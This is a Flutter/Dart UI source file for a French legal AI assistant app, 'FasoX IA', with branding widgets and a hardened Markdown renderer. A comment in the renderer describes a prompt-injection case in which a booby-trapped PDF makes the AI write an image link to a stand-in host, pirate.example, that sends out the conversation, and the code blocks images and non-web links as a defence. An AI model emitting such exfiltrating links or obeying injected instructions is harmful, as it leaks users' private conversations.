import 'dart:math';

import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_markdown_plus/flutter_markdown_plus.dart';
import 'package:url_launcher/url_launcher.dart';

import '../config/theme.dart';

const kAvertissement =
    'Cette réponse est générée par IA et ne constitue pas un avis juridique professionnel.';

// ─── Logo étoile (identique à l'app mobile) ──────────────────────────────────

class FxLogo extends StatelessWidget {
  final double taille;
  final Color? couleur;
  const FxLogo({super.key, this.taille = 72, this.couleur});

  @override
  Widget build(BuildContext context) => SizedBox(
        width: taille,
        height: taille,
        child: CustomPaint(
            painter: _Etoile(couleur ?? Fx.of(context).texte)),
      );
}

class FxLogoTournant extends StatefulWidget {
  final double taille;
  final Color? couleur;
  const FxLogoTournant({super.key, this.taille = 28, this.couleur});
  @override
  State<FxLogoTournant> createState() => _FxLogoTournantState();
}

class _FxLogoTournantState extends State<FxLogoTournant>
    with SingleTickerProviderStateMixin {
  late final AnimationController _c =
      AnimationController(vsync: this, duration: const Duration(seconds: 2))
        ..repeat();

  @override
  void dispose() {
    _c.dispose();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) => RotationTransition(
        turns: _c,
        child: FxLogo(
            taille: widget.taille, couleur: widget.couleur ?? AppColors.or),
      );
}

class _Etoile extends CustomPainter {
  final Color couleur;
  const _Etoile(this.couleur);

  @override
  void paint(Canvas canvas, Size size) {
    final cx = size.width / 2, cy = size.height / 2;
    final r = size.width * 0.46;
    final trait = Paint()
      ..color = couleur
      ..strokeWidth = size.width * 0.045
      ..strokeCap = StrokeCap.round
      ..style = PaintingStyle.stroke;
    final plein = Paint()..color = couleur;
    for (var i = 0; i < 8; i++) {
      final a = i * pi / 4 - pi / 2;
      final fin = Offset(cx + r * cos(a), cy + r * sin(a));
      canvas.drawLine(Offset(cx, cy), fin, trait);
      canvas.drawCircle(fin, size.width * 0.09, plein);
    }
    canvas.drawCircle(Offset(cx, cy), size.width * 0.07, plein);
  }

  @override
  bool shouldRepaint(_Etoile old) => old.couleur != couleur;
}

/// « FasoX IA » : « Faso » dans la couleur du texte, « X IA » en or.
class Marque extends StatelessWidget {
  final double taille;
  final Color? couleur;
  const Marque({super.key, this.taille = 18, this.couleur});
  @override
  Widget build(BuildContext context) => Text.rich(TextSpan(children: [
        TextSpan(
            text: 'Faso',
            style: TextStyle(
                color: couleur ?? Fx.of(context).texte,
                fontSize: taille,
                fontWeight: FontWeight.w700)),
        TextSpan(
            text: 'X IA',
            style: TextStyle(
                color: couleur != null ? AppColors.or : Fx.of(context).accent, fontSize: taille, fontWeight: FontWeight.w700)),
      ]));
}

/// Avatar de l'assistant : cercle noir, étoile dorée.
class AvatarIA extends StatelessWidget {
  final double taille;
  const AvatarIA({super.key, this.taille = 28});
  @override
  Widget build(BuildContext context) => Container(
        width: taille,
        height: taille,
        decoration:
            const BoxDecoration(color: AppColors.noir, shape: BoxShape.circle),
        child: Center(child: FxLogo(taille: taille * .58, couleur: AppColors.or)),
      );
}

// ─── Rendu Markdown (styles du mobile) ───────────────────────────────────────

class TexteJuridique extends StatelessWidget {
  final String texte;
  const TexteJuridique(this.texte, {super.key});

  @override
  Widget build(BuildContext context) {
    final fx = Fx.of(context);
    final p = TextStyle(color: fx.texteDoux, fontSize: 15, height: 1.7);
    return MarkdownBody(
      data: texte,
      // Jamais d'image chargée depuis le texte de l'IA : une image s'affiche sans clic, donc
      // le navigateur irait chercher son adresse tout seul. Un PDF piégé pouvait faire écrire
      // ![](https://pirate.example/?d=<la conversation>) et l'affichage suffisait à l'envoyer.
      // On montre seulement sa description.
      imageBuilder: (_, _, alt) => Text(alt ?? '', style: p),
      onTapLink: (_, href, _) {
        // Le texte vient de l'IA, qui peut être manipulée (injection de prompt) : on
        // n'ouvre que les liens web et mail. Un lien « javascript: » ou « data: »
        // pourrait sinon exécuter du code dans la page.
        final uri = href == null ? null : Uri.tryParse(href);
        if (uri != null && const ['http', 'https', 'mailto'].contains(uri.scheme)) {
          launchUrl(uri);
        }
      },
      styleSheet: MarkdownStyleSheet(
        p: p,
        h1: TextStyle(color: fx.texte, fontSize: 22, fontWeight: FontWeight.bold, height: 1.6),
        h2: TextStyle(color: fx.texte, fontSize: 18, fontWeight: FontWeight.bold, height: 1.6),
        h3: TextStyle(color: fx.accent, fontSize: 15, fontWeight: FontWeight.w600, height: 1.6),
        h2Padding: const EdgeInsets.only(top: 8),
        h3Padding: const EdgeInsets.only(top: 6),
        strong: TextStyle(color: fx.texte, fontWeight: FontWeight.bold),
        em: TextStyle(color: fx.texteDoux, fontStyle: FontStyle.italic),
        a: TextStyle(color: fx.accent, decoration: TextDecoration.underline),
        blockquote: TextStyle(
            color: fx.sombre ? Colors.white60 : Colors.black54,
            fontSize: 14,
            fontStyle: FontStyle.italic,
            height: 1.6),
        blockquoteDecoration: BoxDecoration(
          color: fx.sombre ? AppColors.darkInput : const Color(0xFFF5F5F5),
          border: const Border(left: BorderSide(color: AppColors.or, width: 4)),
        ),
        blockquotePadding: const EdgeInsets.symmetric(horizontal: 16, vertical: 8),
        listBullet: TextStyle(color: fx.accent, fontSize: 15),
        listIndent: 20,
        blockSpacing: 10,
        code: TextStyle(
          color: fx.sombre ? AppColors.or : AppColors.noir,
          backgroundColor: fx.sombre ? const Color(0xFF111111) : AppColors.lightInput,
          fontSize: 13,
          fontFamily: 'monospace',
        ),
        codeblockDecoration: BoxDecoration(
          color: fx.sombre ? const Color(0xFF111111) : AppColors.lightInput,
          borderRadius: BorderRadius.circular(8),
        ),
        codeblockPadding: const EdgeInsets.all(12),
        horizontalRuleDecoration:
            BoxDecoration(border: Border(top: BorderSide(color: fx.ligne))),
        tableBorder: TableBorder.all(color: fx.ligne),
        tableHead: TextStyle(color: fx.texte, fontWeight: FontWeight.w600),
        tableBody: p,
        tableCellsPadding: const EdgeInsets.all(8),
      ),
    );
  }
}

/// « FasoX IA réfléchit... » avec l'étoile qui tourne.
class IndicateurFrappe extends StatelessWidget {
  final String texte;
  const IndicateurFrappe({super.key, this.texte = 'FasoX IA réfléchit...'});
  @override
  Widget build(BuildContext context) => Row(mainAxisSize: MainAxisSize.min, children: [
        const FxLogoTournant(taille: 24),
        const SizedBox(width: 12),
        Text(texte,
            style: TextStyle(
                color: Colors.grey.shade500,
                fontSize: 13,
                fontStyle: FontStyle.italic)),
      ]);
}

void afficherMessage(BuildContext context, String msg, {bool erreur = false}) {
  ScaffoldMessenger.of(context)
    ..hideCurrentSnackBar()
    ..showSnackBar(SnackBar(
      content: Text(msg),
      backgroundColor: erreur ? AppColors.rouge : AppColors.noir,
      width: 420,
      duration: const Duration(seconds: 2),
    ));
}

Future<void> copier(BuildContext context, String texte) async {
  await Clipboard.setData(ClipboardData(text: texte));
  if (context.mounted) afficherMessage(context, 'Copié dans le presse-papiers');
}

/// Bandeau d'erreur rouge pâle, comme sur le mobile.
class BandeauErreur extends StatelessWidget {
  final String texte;
  const BandeauErreur(this.texte, {super.key});
  @override
  Widget build(BuildContext context) => Container(
        width: double.infinity,
        padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 10),
        decoration: BoxDecoration(
          color: AppColors.rouge.withValues(alpha: 0.08),
          borderRadius: BorderRadius.circular(10),
        ),
        child: Row(children: [
          const Icon(Icons.error_outline, color: AppColors.rouge, size: 16),
          const SizedBox(width: 8),
          Expanded(
              child: Text(texte,
                  style: const TextStyle(color: AppColors.rouge, fontSize: 13))),
        ]),
      );
}
